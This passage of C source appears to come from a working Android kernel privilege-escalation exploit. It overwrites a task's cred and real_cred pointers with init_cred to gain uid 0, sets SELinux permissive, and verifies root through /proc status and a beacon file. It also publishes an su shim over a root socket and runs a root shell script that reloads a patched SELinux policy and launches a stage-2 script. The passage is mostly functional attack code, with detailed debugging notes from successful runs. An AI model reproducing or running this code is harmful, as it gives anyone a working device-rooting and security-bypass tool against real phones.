    execl("/system/bin/sh", "sh", g_root_script_path, NULL);
    _exit(1);
  }
  if (worker < 0) {
    pr_warning("fork() for root shell failed errno=%d; parking rooted child\n", errno);
    close(p->uid_w);
    park_rooted_child();
  }
  /* the worker holds a fresh cred copy; this task holds the raw init_cred */
  close(p->uid_w);
  park_rooted_child();
}

/* the route dup2s its block fd over every low fd in the fdset, so keep the
 * child pipes above PSELECT_ROUTE_NFDS or verify reads hit a timerfd */
static int raise_pipe_fd(int fd) {
  int high = fcntl(fd, F_DUPFD, PSELECT_ROUTE_NFDS + 96);
  if (high < 0) {
    pr_warning("pipe fd raise failed fd=%d errno=%d\n", fd, errno);
    return -1;
  }
  close(fd);
  return high;
}

static pid_t spawn_child(struct child_pipes *p) {
  int p1[2], p2[2], p3[2];
  if (pipe(p1) < 0 || pipe(p2) < 0 || pipe(p3) < 0) return -1;
  int *raised[6] = {&p->task_r, &p->task_w, &p->cmd_r,
                    &p->cmd_w,  &p->uid_r,  &p->uid_w};
  int *raw[6] = {&p1[0], &p1[1], &p2[0], &p2[1], &p3[0], &p3[1]};
  for (int i = 0; i < 6; i++) {
    *raised[i] = raise_pipe_fd(*raw[i]);
    if (*raised[i] < 0) return -1;
  }
  pid_t child = fork();
  if (child < 0) return -1;
  if (child == 0) { child_main(p); _exit(1); }
  close(p->task_w); close(p->cmd_r); close(p->uid_w);
  return child;
}

/* Fork the victim and read back the task pointer perf leaked. */
static pid_t spawn_victim(struct child_pipes *p, uintptr_t *task_out) {
  pid_t child = spawn_child(p);
  if (child < 0) return -1;
  uintptr_t task = 0;
  ssize_t nr = read(p->task_r, &task, sizeof(task));
  close(p->task_r);
  *task_out = (nr == (ssize_t)sizeof(task)) ? task : 0;
  return child;
}

typedef int (*write_stage_verify_fn)(void *context);

/* Did the LAST stage's store actually land on the target?
 *
 * The verify callback for W2 asks the child for its uid over a pipe, and that
 * can fail for a reason that has nothing to do with the write: the child's
 * one-second alarm tick calls child_root_payload() the moment it sees a
 * privileged cred, and from then on it no longer services the pipe (and after
 * its cred-pair deadline it _exit(3)s).  Measured 2026-10-03: in gl159/fire16
 * every route won -- `mcast route done=1 calls=1 success=1` -- the child even
 * logged `cred=4294967168` (i.e. the cred half DID land), yet the parent's
 * verify never got an answer, so got_root stayed 0, the second shot was
 * skipped for lack of a gate, the pair never closed and the run died as
 * "W2 failed after 15 rounds".  A store that lands is a fact the parent owns
 * without asking anybody, so record it and gate the second shot on it. */
static int g_last_write_routed;

/* verify == NULL means "this stage has no verifier" -- the caller tracks the
 * outcome itself (g_last_write_routed, the child's uid answer).  It must NOT be
 * called: measured 2026-10-03 14:42, the W2 "real_cred (fresh page)" second
 * shot passes NULL,NULL, retry_write_stage() called it anyway, and the runner
 * died with `FAULT sig=11 addr=0x0 pc=0` inside retry_write_stage -- register
 * dump (gl171): x0=0 x1=0, lr=0x282d34 (retry_write_stage), and x6/x7 still
 * held the tail of the "(post-route)" string.  That crash, not seccomp, is what
 * ended the app-domain chain ~1 s after the credential normalisation. */
/* A NULL verifier means "cannot verify", NOT "verified".
 *
 * This returned an unconditional 1 because calling a NULL function pointer
 * crashed (measured 2026-10-03 14:42: FAULT sig=11 addr=0x0 pc=0 inside
 * retry_write_stage, gl171, x0=0 x1=0).  But "optimistic 1" made every
 * unverifiable stage report success at the PRE-check loop head, i.e. after a
 * failed attempt the loop returned 1 WITHOUT WRITING ANYTHING.  Measured
 * 2026-10-07 03:1x on the one stage whose whole job is closing the cred pair
 * (work/sweep-2026-10-07_030505/presteal40-a2.log):
 *
 *   W2: real_cred (fresh page) attempt 1/5
 *   === W2: real_cred (fresh page) === target=...390 mode=2 leaf=0
 *   witness[...]: page ... -> MISS(buddy)
 *   page ... is NOT ours -- REFUSING to ignite on it
 *   W2: real_cred (fresh page) attempt 1 route failed; backing off
 *   W2: real_cred (fresh page) attempt 2/5
 *   second shot (fresh page) routed=1          <-- NO banner, NO route, NO write
 *
 * and the child still reported `cred pair never closed (cred=4294967168
 * real=2000)`.  So the second shot only ever got ONE real attempt, and the
 * "success" that followed was fabricated -- reported as routed=1 by the caller.
 *
 * For a NULL verifier the route result IS the result, so the honest answer is
 * g_last_write_routed, which do_one_write() sets only on a real route (and
 * which retry_write_stage() clears at entry, so it cannot leak from an earlier
 * stage). */
static int stage_verify_ok(write_stage_verify_fn verify, void *context) {
  return verify ? verify(context) : g_last_write_routed;
}

static int retry_write_stage(
    const char *stage, uintptr_t target, int mode, int attempts,
    useconds_t settle_usec, write_stage_verify_fn verify, void *context,
    int leaf) {
  g_last_write_routed = 0;
  /* no attempt can move a target that is wrong by construction, and the
   * stage belongs in the log with the address rather than the route */
  if (!in_direct_map(target)) {
    pr_warning("%s: target 0x%016zx is outside the direct map, not attempting\n",
               stage, target);
    return 0;
  }
  /* GHOSTLOCK_MAX_ATTEMPTS=<n> caps the loop.  Every route after the first is
   * unreliable on this device (attempt 2+ panics), so an experiment that only
   * needs one landing -- e.g. checking a target that must be read from
   * outside the process -- wants exactly one. */
  {
    const char *e = getenv("GHOSTLOCK_MAX_ATTEMPTS");
    if (e && *e) {
      int n = atoi(e);
      if (n > 0 && n < attempts) attempts = n;
    }
  }
  for (int attempt = 1; attempt <= attempts; attempt++) {
    pr_info("%s attempt %d/%d\n", stage, attempt, attempts);
    /* the previous attempt's write can land after its verify read; check
     * before paying for another heap spray */
    if (attempt > 1 && stage_verify_ok(verify, context)) return 1;
    if (attempt == 1) slab_drain();
    int routed = do_one_write(target, stage, mode, leaf);
    if (routed) g_last_write_routed = 1;
    if (!routed) {
      pr_warning("%s attempt %d route failed; backing off\n", stage, attempt);
      usleep(100000);
      continue;
    }
    if (settle_usec) usleep(settle_usec);
    if (stage_verify_ok(verify, context)) return 1;
    usleep(50000);
  }
  /* the last write can land after its verify read */
  return stage_verify_ok(verify, context);
}

static int verify_selinux_stage(void *context) {
  (void)context;
  if (!check_selinux_off()) return 0;
  pr_success("SELinux permissive\n");
  return 1;
}

struct w2_stage_context {
  struct child_pipes *pipes;
};

/* VERIFIER FOR THE real_cred HALF OF THE CRED PAIR.
 *
 * The pair must end up EQUAL (commit_creds() has BUG_ON(task->cred != old),
 * old = real_cred), and the first half (task->cred, +0x798) is written by the
 * W2 stage.  The second half (task->real_cred, +0x790) is written by its own
 * stage, which until now passed verify==NULL -- so nothing checked it, and a
 * "route won" was accepted as a landing.
 *
 * The parent CAN check it: /proc/<pid>/status "Uid:" is printed from
 * get_task_cred() -> __task_cred() -> task->real_cred (fs/proc/array.c v5.15),
 * i.e. exactly the pointer that stage writes.  Confirmed on this kernel by
 * disassembling proc_pid_status (0xffffffc00864c8f4: two `add x9,x20,#0x790`,
 * no #0x798 anywhere in the function).
 *
 * So: read the child's real_cred uid before the stage, and treat "it changed"
 * as the landing signal.  Any change works -- 0 when the new cred survives
 * clean, the 0xFFFFFF80-class pointer residue when the relink collateral
 * stamped the cred head.  No magic value is assumed. */
struct realcred_ctx {
  pid_t pid;
  int before;
};

static int realcred_uid_of(pid_t pid) {
  int uid = -1, mode = 0, filters = 0, err = 0;
  if (pid <= 0) return -1;
  /* proc_status_of() returns 1 on SUCCESS (see its callers) -- not 0. */
  if (!proc_status_of(pid, &uid, &mode, &filters, &err)) return -1;
  return uid >= 0 ? uid : -1;
}

static int verify_realcred_stage(void *context) {
  struct realcred_ctx *c = (struct realcred_ctx *)context;
  if (!c || c->before < 0) return 0;
  int now = realcred_uid_of(c->pid);
  if (now < 0) return 0;
  if (now == c->before) return 0;
  pr_success("real_cred store verified: child real_cred uid %d -> %d\n",
             c->before, now);
  return 1;
}

/* ---- PARENT-SIDE VERDICT FOR THE W2 cred STORE (cap_effective) -----------
 *
 * verify_w2_stage() asks the child over the command pipe, and the child STOPS
 * SERVICING THAT PIPE the moment it is rooted -- so a perfectly good cred swap
 * reads as "no answer" and the stage returns 0, which makes retry_write_stage
 * write AGAIN.  Measured 2026-10-07 03:3x (work/sweep-2026-10-07_033453/
 * presteal40-a2.log): W2: cred ran walk#2, walk#3 and walk#4 -- three extra
 * walks, each re-stamping and re-writing the same target, each with its own
 * collateral stamp inside the global init_cred and its own chance of the
 * +0x1b0/+0x4b8 crashes.  It also delays the real_cred half past the child's
 * GHOSTLOCK_PAIR_WAIT budget (45 s), which is exactly the race that leaves the
 * pair un-closed.
 *
 * The parent can decide this WITHOUT the child: /proc/<pid>/status CapEff comes
 * from cred->cap_effective.  The shell credential the victim starts with has
 * NO capabilities (CapEff = 0) and init_cred has the full set, so
 *     CapEff != 0   <=>   task->cred is no longer the shell cred
 * is an independent, parent-side verdict on exactly the store W2 performs.
 * It also keeps the "route won != store landed" rule honest: a route that
 * missed leaves CapEff at 0 and the stage retries. */
static pid_t g_verify_child_pid = -1;

static long long cap_effective_of(pid_t pid) {
  char path[64];
  snprintf(path, sizeof path, "/proc/%d/status", (int)pid);
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  char buf[4096];
  ssize_t n = read(fd, buf, sizeof buf - 1);
  close(fd);
  if (n <= 0) return -1;
  buf[n] = 0;
  char *p = strstr(buf, "CapEff:");
  if (!p) return -1;
  return (long long)strtoull(p + 7, NULL, 16);
}

static int verify_cred_swap_stage(void *context) {
  (void)context;
  if (g_verify_child_pid <= 0) return 0;
  long long caps = cap_effective_of(g_verify_child_pid);
  if (caps <= 0) return 0;
  pr_success("cred swap verified from the parent: child CapEff=%llx (was 0)\n",
             caps);
  return 1;
}

struct w3_stage_context {
  struct child_pipes *pipes;
  int leaf_to_target8; /* 1: leaf write lands on [target+8], 0: [target] */
};

/* ---- BAKED-IN SELINUX RESTORE -----------------------------------------
 * Restoring SELinux is NOT optional and must not depend on the root script
 * reaching its own restore block.  Measured 2026-10-02 21:5x: a chain that DID
 * produce a working `su -c id` (uid=0) still left enforce=0 -- the handoff
 * branch exited before the script's restore -- and the resulting audit flood
 * killed system_server and then zygote: UI gone, `dumpsys` dead, `adb reboot`
 * a no-op, `setprop ctl.start zygote` refused by init.  Hard reset required.
 *
 * So the tool restores through the root shell itself, the moment it exists:
 * checkreqprot=0, enforce=1, and a policy reload (which is what repairs the
 * stale policycap that W1's store leaves behind).  Then it verifies. */
/* IS THE ROOT CHANNEL ACTUALLY USABLE?
 *
 * `su` existing in the home directory is NOT the same as `su` working, and a
 * shim that cannot connect is worse than no shim at all: it advertises a dead
 * exploit, and the tool's own recovery (which runs through this very socket)
 * silently stops working.  Measured 2026-10-03 02:35 on this unit:
 *   avc: denied { write }   for name="glroot.sock" ino=51511
 *        scontext=u:r:shell:s0 tcontext=u:object_r:shell_data_file:s0
 *        tclass=sock_file permissive=0
 *   avc: denied { getattr } for path="/data/local/tmp/glroot.sock"
 *        scontext=u:r:shell:s0 tclass=sock_file permissive=0
 * i.e. restorecon DID put the right type on the socket, but the policy grants
 * `shell` read/write on shell_data_file for the FILE class only -- never for
 * sock_file.  The listener is created by a kernel-domain task, so under
 * enforcing no shell-domain client (us, or the su shim) can reach it; the
 * channel only ever worked inside the permissive window (that is why the
 * 01:38 run succeeded).
 *
 * So probe it, from THIS process -- the shell domain, exactly the context `su`
 * runs in -- and let the caller publish or withdraw the shim accordingly.
 * ENOENT/ECONNREFUSED are retried (the payload binds the socket a few seconds
 * after the pair closes); a policy EACCES is final, no point waiting. */
static int gl_channel_probe(const char *path, int wait_ms) {
  int waited = 0;
  for (;;) {
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return -errno;
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof sa);
    sa.sun_family = AF_UNIX;
    snprintf(sa.sun_path, sizeof sa.sun_path, "%s", path);
    if (connect(fd, (struct sockaddr *)&sa, sizeof sa) == 0) {
      close(fd);
      return 0;
    }
    int e = errno;
    close(fd);
    if (e != ENOENT && e != ECONNREFUSED) return -e;
    if (waited >= wait_ms) return -ETIMEDOUT;
    usleep(500000);
    waited += 500;
  }
}

/* GHOSTLOCK_KEEP_PERMISSIVE=1 keeps enforce=0 ON PURPOSE.
 *
 * The socket channel is unreachable from the shell domain while enforcing (see
 * gl_channel_probe for the AVC), so an operator who needs a live root shell for
 * one session has to pick: a usable `su`, or enforcing.  The default stays
 * enforcing (the 2026-10-02 audit-flood incident); this switch makes the choice
 * explicit and logged -- and it still repairs the two things that actually
 * caused the flood (checkreqprot, and the stale policycap via the reload). */
static int keep_permissive_wanted(void) {
  const char *e = getenv("GHOSTLOCK_KEEP_PERMISSIVE");
  return e && *e && strcmp(e, "0") != 0;
}

static void restore_selinux_through_root(void) {
  char su[400];
  snprintf(su, sizeof su, "%s/su", g_home_dir);
  for (int i = 0; i < 50; i++) {          /* give the payload time to publish su */
    if (access(su, X_OK) == 0) break;
    usleep(100000);
  }
  const char *cmds =
      /* (0) W1's 64-bit store leaves checkreqprot non-zero; upstream clears it
       *     before anything else in its root script (attack/ops.cpp:307). */
      "echo 0 > /sys/fs/selinux/checkreqprot 2>/dev/null; "
      /* (1) POLICY RELOAD -- upstream's recipe, not ours.
       *     Upstream (attack/ops.cpp:337-376) does NOT do `cat policy > load`:
       *     it dumps the policy, patches byte 23 with the Android netlink flags
       *     (bits 30/31) that the kernel's own dump omits, then runs
       *     `load_policy` and only accepts it once /sys/fs/selinux/status
       *     (offset 12, the policyload counter) actually moves -- retried 10x.
       *     A raw `cat policy > /sys/fs/selinux/load` therefore reloads a policy
       *     that silently LACKS those bits.  Since this reload is also what
       *     repairs selinux_state.initialized (and the stale policycap), it has
       *     to happen BEFORE restorecon: while initialized reads false every
       *     SID->context lookup fails, so getfilecon() fails and restorecon
       *     silently relabels NOTHING (measured 2026-10-02: 180x "called before
       *     initial load_policy on unknown SID" while restorecon ran). */
      "P=/data/local/tmp/.gl_policy_fix; "
      "cat /sys/fs/selinux/policy >$P 2>/dev/null; "
      "C=$(od -An -tu1 -j23 -N1 $P 2>/dev/null | tr -d ' '); "
      "if [ -n \"$C\" ]; then "
      "  printf '\\0%03o' $((C | 192)) >$P.b23; "
      "  dd if=$P.b23 of=$P bs=1 seek=23 count=1 conv=notrunc 2>/dev/null; "
      "fi; "
      "B=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status 2>/dev/null | tr -d ' '); "
      "for i in $(seq 1 10); do "
      "  load_policy $P >/dev/null 2>&1; "
      "  A=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status 2>/dev/null | tr -d ' '); "
      "  [ -n \"$A\" ] && [ \"$A\" != \"$B\" ] && break; "
      "  sleep 1; "
      "done; "
      "rm -f $P $P.b23; "
      /* (2) LABELS.  Not in upstream at all -- upstream never needs it, because
       *     its guard never lets an even byte reach selinux_state.initialized.
       *     We do, because 2026-10-01 and 2026-10-02 both wrote those bytes and
       *     left real victims on disk (Bluetooth's bt_config.conf, stuck at
       *     u:object_r:unlabeled:s0: enforcing then stops the owner from
       *     renaming or unlinking its own file and the stack aborts).  A reboot
       *     does not relabel existing inodes; restorecon is the only fix, and
       *     only while permissive + initialized.  It also gives the payload's
       *     own su / glroot.sock a real type, so enabling enforcing no longer
       *     locks us out of our own root shell. */
      /* /persist excluded on purpose -- see the note at the first restorecon call site. */
      "restorecon -R /data/local/tmp /data/misc /data/system 2>/dev/null; "
      /* The payload publishes `su` and `glroot.sock` as its script starts, and
       * that can happen AFTER the line above: measured 2026-10-03 01:38 on a
       * successful chain, su and glroot.info came out as
       * u:object_r:shell_data_file:s0 but glroot.sock was still unlabeled, so
       * the host could not connect to it ("gl: connect .../glroot.sock:
       * Permission denied").  Settle briefly and relabel a second time, still
       * permissive, before enforcing goes back on. */
      "sleep 3; restorecon -R /data/local/tmp 2>/dev/null; "
      /* (3) Flags last.  GHOSTLOCK_KEEP_PERMISSIVE=1 leaves enforce at 0 so the
       *     root channel stays reachable for the session (see the helper). */
      "echo 0 > /sys/fs/selinux/checkreqprot 2>/dev/null; "
      /* ---- STAGE-2 HOOK (permissive window, root, kernel domain) ----------
       * This is the last moment at which anything can be done: as soon as
       * enforce goes back to 1 the payload's root child (u:r:kernel:s0) cannot
       * even exec `tr`, so the file channel goes deaf and every later step is
       * impossible.  Everything that needs root -- the partition write
       * protection and the Magisk bring-up -- therefore lives here, behind a
       * device-side script, and under a hard timeout so a hang can never leave
       * the device permissive (audit flood -> watchdog kills system_server).
       * HOME_DIR is exported because `su -c` does not inherit the caller's. */
      "if [ -x /data/local/tmp/glstage.sh ]; then "
      "  HOME_DIR=\"$HOME_DIR\" timeout 75 /system/bin/sh /data/local/tmp/glstage.sh; "
      /* Literal path, not $HOME_DIR: inside `su -c` the caller's HOME_DIR is not
       * exported, so >>"$HOME_DIR/gl.out" became >>/gl.out and died with
       * "can't create /gl.out: Read-only file system" (measured 2026-10-05 20:29). */
      "  echo \"[*] stage rc=$?\" >>/data/local/tmp/gl.out; "
      "fi; "
      "if [ \"$GHOSTLOCK_KEEP_PERMISSIVE\" = \"1\" ]; then "
      "  echo 0 > /sys/fs/selinux/enforce 2>/dev/null; "
      "else "
      "  echo 1 > /sys/fs/selinux/enforce 2>/dev/null; "
      "fi; true";
  pid_t p = fork();
  if (p == 0) {
    execl(su, "su", "-c", cmds, (char *)NULL);
    _exit(127);
  }
  if (p > 0) { int st = 0; waitpid(p, &st, 0); }

  int want_perm = keep_permissive_wanted();
  char seen_e = '?', seen_c = '?';
  int ok = 0;
  for (int i = 0; i < 40 && !ok; i++) {
    char b1[8] = {0}, b2[8] = {0};
    int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
    int cf = open("/sys/fs/selinux/checkreqprot", O_RDONLY);
    if (ef >= 0) { ssize_t r = read(ef, b1, sizeof b1 - 1); (void)r; close(ef); }
    if (cf >= 0) { ssize_t r = read(cf, b2, sizeof b2 - 1); (void)r; close(cf); }
    seen_e = b1[0] ? b1[0] : '?';
    seen_c = b2[0] ? b2[0] : '?';
    if (b2[0] == '0' && (want_perm ? b1[0] == '0' : b1[0] == '1')) { ok = 1; break; }
    usleep(250000);
  }
  if (ok && want_perm)
    pr_warning("SELinux left PERMISSIVE ON PURPOSE (GHOSTLOCK_KEEP_PERMISSIVE=1): "
               "checkreqprot=0 and the policy was reloaded -- the two things that "
               "actually caused the 2026-10-02 flood are fixed -- but every denial "
               "is audited now, so watch `logcat -b all | grep -c 'avc: denied'` "
               "and reboot as soon as the session is over\n");
  else if (ok)
    pr_success("SELinux restored through root (enforce=1 checkreqprot=0)\n");
  /* Why we still ask for a reboot even though permissive is a SUPPORTED state
   * (Steve, 2026-10-06): the hazard is NOT permissive.  It is
   *   (a) checkreqprot != 0 -- the audit-flood path, and it does not self-heal;
   *   (b) selinux_state.initialized bit0 == 0 -- while it reads false every
   *       inode created is written with NO security xattr and stays
   *       u:object_r:unlabeled:s0 forever, and it also breaks the cure
   *       (getfilecon() fails, so `restorecon -R` silently relabels nothing).
   *       Measured 2026-10-01: bluetooth's /data/misc/bluedroid/bt_config.conf
   *       -> "WriteToFile: unable to commit ... Permission denied" -> SIGABRT
   *       -> the manager parks the restart for 4.5 h, i.e. Bluetooth is dead.
   * (b) is exactly what the prepare_kernel_page parity gate prevents
   * (util.c:3108-3195, strict by default); it is NOT a reason to distrust
   * permissive, and the old wording here ("leaving it permissive kills
   * system_server then zygote") was the false story that got it blamed. */
  else if (want_perm)
    pr_warning("SELinux left permissive with checkreqprot=%c (want 0) -- REBOOT "
               "NOW: checkreqprot!=0 floods audit and does not self-heal\n",
               seen_c);
  else
    pr_warning("SELinux restore through root FAILED (enforce=%c checkreqprot=%c)"
               " -- REBOOT NOW: checkreqprot!=0 floods audit; and if "
               "selinux_state.initialized reads false, every inode created from "
               "now on lands u:object_r:unlabeled:s0\n", seen_e, seen_c);
}

/* ---- INDEPENDENT RESTORE AGENT ----------------------------------------
 * The restore must NOT hang off the W2 success path.  Measured 2026-10-02
 * 22:04 (gl152 / fire8): the parent blocked forever inside verify_w2_stage()'s
 * uid_r read while the child had ALREADY produced a working `su -c id` -- so
 * `if (got_root) restore_selinux_through_root();` was never reached, the device
 * sat in permissive, and the audit flood killed system_server and then zygote.
 * A hung parent and a failed exploit look identical from userspace, so this
 * runs as its OWN process, forked before W2, and watches for the payload's
 * artefacts instead of for the parent's control flow.
 *
 * It fires on a FRESH su or glroot.sock (inode/mtime change) so a leftover
 * artefact from a previous run cannot make it enforce while W1/W2 still need
 * permissive, and it has a last-resort timeout so the device is never left
 * permissive indefinitely. */
static void restore_agent(void) {
  char su[400], sock[400];
  snprintf(su, sizeof su, "%s/su", g_home_dir);
  snprintf(sock, sizeof sock, "%s/glroot.sock", g_home_dir);

  struct stat s0;
  int had = (stat(su, &s0) == 0);

  for (int i = 0; i < 900; i++) {          /* up to 90 s */
    int fresh = 0;

    struct stat s1;
    if (stat(su, &s1) == 0) {
      if (!had || s1.st_ino != s0.st_ino ||
          s1.st_mtim.tv_sec != s0.st_mtim.tv_sec ||
          s1.st_mtim.tv_nsec != s0.st_mtim.tv_nsec)
        fresh = 1;
    }
    if (!fresh && had) {
      struct stat g1;
      if (stat(sock, &g1) == 0 && g1.st_mtim.tv_sec > s0.st_mtim.tv_sec)
        fresh = 1;
    }

    int permissive = 0;
    int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (ef >= 0) {
      char b[4] = {0};
      ssize_t r = read(ef, b, sizeof b - 1);
      (void)r;
      close(ef);
      permissive = (b[0] == '0');
    }

    if (fresh || (i == 600 && permissive)) {   /* 60 s fallback */
      pr_warning("restore agent: %s -- restoring SELinux\n",
                 fresh ? "payload artefacts appeared" : "60 s timeout, still permissive");
      restore_selinux_through_root();
      _exit(0);
    }
    usleep(100000);
  }
  _exit(0);
}

/* A BOUNDED pipe read.
 *
 * The child stops servicing these pipes the instant its one-second alarm tick
 * sees a privileged cred: it goes into child_root_payload() and never returns.
 * A plain blocking read() therefore stalls the parent until the child dies.
 * Measured 2026-10-03 02:5x (gl161), with GHOSTLOCK_PAIR_WAIT at its 45 s
 * default: the cred store landed at ~T+11 s, the child entered the payload,
 * the parent sat inside read() for the whole 45 s, the child hit its deadline
 * and _exit(3)'d, and only THEN did the parent regain control and run the
 * second store -- with no child left to close the pair for.  Ordering in that
 * log is the proof:
 *   cred pair never closed (cred=4294967168 real=2000) -- refusing to commit
 *   W2 verify got no answer ... running the second shot anyway
 *   W2: real_cred (fresh page) attempt 1/1
 * Success needs the second store to land WHILE the child is still waiting, so
 * every probe here gets a deadline (which is also why fire4, the 10-02 success,
 * shows the pair closing before the uid is ever read). */
static int pipe_read_bounded(int fd, void *buf, size_t len, int ms) {
  struct pollfd pfd;
  pfd.fd = fd;
  pfd.events = POLLIN;
  pfd.revents = 0;
  if (poll(&pfd, 1, ms) <= 0) return -1;   /* timeout (or error) */
  return (int)read(fd, buf, len);
}

/* W2 LANDING WITNESS, INDEPENDENT OF THE ROUTE.
 *
 * `g_last_write_routed` only means "the consumer's sched_setattr returned 0".
 * The judge audit of 2026-10-03 ranked using it as the W2 verdict as the single
 * most dangerous judge in this payload, because it is NEITHER sufficient (the
 * walk can report success without storing anything -- which shape it loads is
 * decided by the stamp's own triple, see round115 section 13) NOR necessary (the
 * store can land and the run die before the consumer reports, e.g. gl182).
 *
 * The independent read is the child's beacon, which since gl184 reports the
 * LEADER's uid -- and the leader IS child_task, the task W2 writes.  So
 * `lead_uid=0` means the cred pointer really was replaced, measured by a
 * different task in the same process.  Phase 1: used as an OR (never a veto),
 * so a run the old logic would throw away as "W2 failed" is kept when the
 * evidence says it actually rooted. */
static int lead_uid_is_root(void) {
  const char *path = beacon_path();
  if (!path) return 0;
  /* REQUIRED: the beacon must belong to THIS boot.
   *
   * The beacon file survives reboots (it lives in the home/publish dir), and
   * uid_beacon stamps every line with the kernel boot id for exactly this
   * reason -- but this reader used to ignore it, so a beacon written by an
   * earlier boot was read as the CURRENT verdict (observed 2026-10-10: the app
   * route's beacon still said boot_id=8faba134 while the loop was running on a
   * later boot).  A stale "lead_uid=0" would be a false ROOT and a stale
   * "lead_uid!=0" a false NOT-ROOT; either way the verdict must not be trusted.
   * Read the live boot id and require an exact match. */
  char live[80] = {0};
  {
    FILE *lf = fopen("/proc/sys/kernel/random/boot_id", "re");
    if (lf) {
      if (fgets(live, sizeof live, lf)) {
        char *nl = strchr(live, '\n');
        if (nl) *nl = 0;
      }
      fclose(lf);
    }
  }
  FILE *f = fopen(path, "re");
  if (!f) return 0;
  char line[400];
  int uid = -1, mode = -1, fresh = 0;
  if (fgets(line, sizeof line, f)) {
    char *b = strstr(line, "boot_id=");
    if (b && live[0]) {
      char bid[80];
      int i = 0;
      for (b += 8; *b && *b != ' ' && i < (int)sizeof bid - 1; b++) bid[i++] = *b;
      bid[i] = 0;
      fresh = (bid[0] && strcmp(bid, live) == 0);
    }
    char *p = strstr(line, "lead_uid=");
    if (p) uid = atoi(p + 9);
    p = strstr(line, "lead_seccomp=");
    if (p) mode = atoi(p + 13);
  }
  fclose(f);
  if (!fresh) {
    pr_info("W2 witness: beacon is stale (boot_id mismatch) -- ignored\n");
    return 0;
  }
  if (uid == 0) {
    pr_success("W2 witness: beacon lead_uid=0 -- child_task really is uid 0 "
               "(independent of the route)\n");
    return 1;
  }
  if (uid > 0)
    pr_info("W2 witness: beacon lead_uid=%d lead_seccomp=%d -- NOT rooted\n",
            uid, mode);
  return 0;
}

static int verify_w2_stage(void *context) {
  struct w2_stage_context *stage = context;
  /* The child stops servicing this pipe the moment it is rooted, and it may
   * also have exited -- so a dead pipe is NOT a failure verdict.  Fall back to
   * the parent-side caps read (see verify_cred_swap_stage) instead of returning
   * 0, which used to make retry_write_stage rewrite the same target up to
   * GHOSTLOCK_MAX_ATTEMPTS times. */
  if (write(stage->pipes->cmd_w, "C", 1) != 1)
    return verify_cred_swap_stage(NULL);

  uint32_t child_uid = 9999;
  if (pipe_read_bounded(stage->pipes->uid_r, &child_uid, sizeof(child_uid),
                        3000) != (int)sizeof(child_uid)) {
    pr_warning("W2 uid probe: no answer within 3s (expected whenever the child "
               "already went into the payload) -- using the parent-side CapEff "
               "read instead of declaring failure\n");
    return verify_cred_swap_stage(NULL);
  }
  pr_info("child uid = %u (0x%08x) %s\n", child_uid, child_uid,
          (child_uid == 0)            ? "-- plain uid 0"
          : ((child_uid >> 24) == 0xFF) ? "-- cred swap landed (pointer "
                                          "high half over uid)"
                                        : "-- NOT rooted");
  /* The primitive's own relink store is the reason this cannot simply test
   * for 0.  Writing the cred pointer performs `*(value) = ...` as collateral
   * (rb_set_parent_color(child = value, ...)), i.e. it stamps 8 bytes over the
   * *first* 8 bytes of the cred it just installed -- {usage, uid} of the live
   * init_cred.  So a SUCCESSFUL swap makes the child's getuid() return the high
   * half of a kernel pointer: 0xFFFFFF80 for every direct-map address on this
   * device (all of them live at 0xffffff80xxxxxxxx).  The old test
   * (`child_uid != 0 -> fail`) therefore rejected exactly the runs that worked:
   * measured 2026-09-30, the parent printed "W2 failed after 15 rounds" and
   * exited while the child had in fact been rooted, so the payload -- and with
   * it glroot.sock and the su shim -- never started (log: glrun.log, with the
   * child reporting 4294967168 = 0xFFFFFF80).  Accept both signatures: 0 when
   * nothing was clobbered, and the pointer high half when it was. */
  if (child_uid != 0 && (child_uid >> 24) != 0xFF) return 0;
  pr_success("child is root!\n");
  return 1;
}

/* W3 VERDICT THAT DOES NOT ASK THE CHILD OVER A PIPE.
 *
 * verify_seccomp_probe_stage() sends 'F' down the command pipe and reads the
 * answer back -- but the child STOPS SERVICING THAT PIPE the moment it is
 * rooted, which is exactly the situation W3 runs in (it always follows a
 * successful W2).  So the pipe probe can only ever report "no answer" there,
 * and W3 was scored as a failure even when both of its writes routed.
 *
 * Measured 2026-10-03 21:00 (bench-2026-10-03_205712, gl180): W1 landed, W2
 * closed the cred pair, `doors open` fired, both W3 writes routed
 * (`mcast route won seq=1 walk#7` / `walk#8`) -- and the loop still re-sprayed
 * because the probe said nothing.  The retry then walked a page whose
 * rb_leftmost was a kernel-stack pointer and panicked.  i.e. the "W3 0/10"
 * in the baseline was at least partly a MEASUREMENT defect, and W3 may already
 * have been landing.
 *
 * The independent witness is the beacon file the CHILD writes itself (see
 * uid_beacon()): its own /proc/self/status always works for it, and the parent
 * only has to read a file.  Poll briefly, because the beacon observes the
 * transition asynchronously. */
static int verify_child_seccomp_beacon(void *context) {
  (void)context;
  const char *path = beacon_path();
  if (!path) return 0;               /* beacon not enabled -> no witness */
  int l_ok = -1, l_uid = -1, l_seccomp = -1;
  char raw[400];
  raw[0] = 0;
  for (int i = 0; i < 20; i++) {     /* up to ~1 s */
    FILE *f = fopen(path, "re");
    if (f) {
      if (fgets(raw, sizeof raw, f)) {
        char *nl = strchr(raw, '\n');
        if (nl) *nl = 0;
        char *p;
        if ((p = strstr(raw, "lead_ok="))) l_ok = atoi(p + 8);
        if ((p = strstr(raw, "lead_uid="))) l_uid = atoi(p + 9);
        if ((p = strstr(raw, "lead_seccomp="))) l_seccomp = atoi(p + 13);
      }
      fclose(f);
    }
    if (l_ok == 0) {
      /* The LEADER is no longer readable from this thread's uid -- which means
       * its cred was replaced by init_cred (uid 0).  That is W2 landing, and it
       * also closes this channel: a 10089-uid thread cannot read a uid-0
       * task's status.  Reported as "no W3 verdict", never as success. */
      pr_warning("W3 beacon: leader status unreadable (lead_errno in line) -> "
                 "cred swap landed; W3 cannot be judged this way\n");
      if (raw[0]) pr_info("W3 beacon line: %s\n", raw);
      return 0;
    }
    if (l_ok == 1 && l_seccomp == 0) {
      pr_success("W3 beacon: THE TASK WE WROTE (the leader) reports seccomp=0\n");
      pr_success("W3 beacon line: %s\n", raw);
      return 1;
    }
    usleep(50000);
  }
  /* Log the WHOLE line: lead_seccomp is the verdict and comm is the
   * where-did-a-NULL-store-land oracle. */
  if (raw[0]) {
